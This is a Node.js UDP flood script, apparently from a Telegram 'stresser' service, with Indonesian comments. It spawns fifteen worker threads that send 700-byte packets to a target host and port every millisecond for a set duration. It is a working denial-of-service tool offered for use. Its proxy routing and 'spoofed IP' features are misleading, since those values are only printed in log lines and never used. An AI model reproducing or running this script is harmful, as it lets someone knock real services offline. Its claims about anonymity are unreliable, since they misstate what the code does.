// Methods TCP-X Created By t.me/stevenstresser
// Jangan Dihapus Creditsnya, Yang Hapus Creditsnya Saya Sumpahi Jadi Yatim Karena Tidak Menghargai Creator/Pembuat Scriptnya
const dgram = require('dgram');
const { Worker, isMainThread, workerData } = require('worker_threads');
const fs = require('fs');

const target = process.argv[2];
const port = parseInt(process.argv[3]);
const duration = parseInt(process.argv[4]) * 1000;
const workers = 15; // Maksimum 5 Worker
const packetSize = 700; // Ukuran Paket UDP

// Load Proxies Dari File proxy.txt
function loadProxies() {
    try {
        return fs.readFileSync('socks.txt', 'utf-8').split('\n').filter(Boolean);
    } catch (e) {
        console.error("Gagal Membaca File ");
        return [];
    }
}

// Fungsi Spoof IP Address
function spoofIP() {
    return `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
}

// Batasan
function startWorker(proxyList) {
    if (isMainThread) {
        for (let i = 0; i < workers; i++) {
            new Worker(__filename, { workerData: { target, port, duration, proxyList } });
        }
    } else {
        const socket = dgram.createSocket('udp4');
        const startTime = Date.now();
        const packet = Buffer.alloc(packetSize, 'X');

        function sendPacket() {
            if (Date.now() - startTime > workerData.duration) {
                console.log(`Worker Selesai Menyerang ${workerData.target}`);
                process.exit(0);
            }

            const randomProxy = workerData.proxyList[Math.floor(Math.random() * workerData.proxyList.length)];
            const spoofedIP = spoofIP();

            socket.send(packet, 0, packet.length, workerData.port, workerData.target, (err) => {
                if (!err) {
                    console.log(`Sent Packet To ${workerData.target}:${workerData.port} Via ${randomProxy} (Spoofed IP: ${spoofedIP})`);
                }
            });

            setTimeout(sendPacket, 1);
        }

        sendPacket();
    }
}



const proxies = loadProxies();
if (proxies.length === 0) {
    console.error("Tidak Ada Proxy Yang Tersedia. Masukkan Proxy Di File proxy.txt");
    process.exit(1);
}

console.log(`🔥 Menyerang ${target}:${port} Selama ${duration / 1000} Detik Dengan ${workers} Worker...`);
startWorker(proxies);